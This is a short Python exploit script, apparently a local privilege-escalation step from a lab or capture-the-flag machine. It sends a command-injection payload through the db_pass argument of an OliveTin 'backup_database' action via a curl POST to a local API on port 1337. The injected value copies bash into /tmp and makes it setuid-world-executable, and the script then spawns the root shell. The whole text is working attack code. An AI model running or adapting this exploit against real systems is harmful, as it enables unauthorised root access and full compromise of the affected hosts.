import json
payload = json.dumps({
        "actionId": "backup_database",
        "arguments": [
            {"name": "db_user", "value": "x"},
            {"name": "db_pass", "value": "x'; cp /bin/bash /tmp/bash; chmod 4777 /tmp/bash; #"},
            {"name": "db_name", "value": "x"},
        ],
    })

import base64
payload_b64 = base64.b64encode(payload.encode()).decode()
script = (
    "#!/bin/bash\n"
    f"echo {payload_b64} | base64 -d > /tmp/pwn.json\n"
    "curl -s -X POST "
    "http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait "
    '-H "Content-Type: application/json" '
    "-d @/tmp/pwn.json\n"
)
with open("/tmp/root.sh", "w") as f:
    f.write(script)

import os
os.system("chmod +x /tmp/root.sh")
os.system("bash -c /tmp/root.sh")
os.system("/tmp/bash -ip")
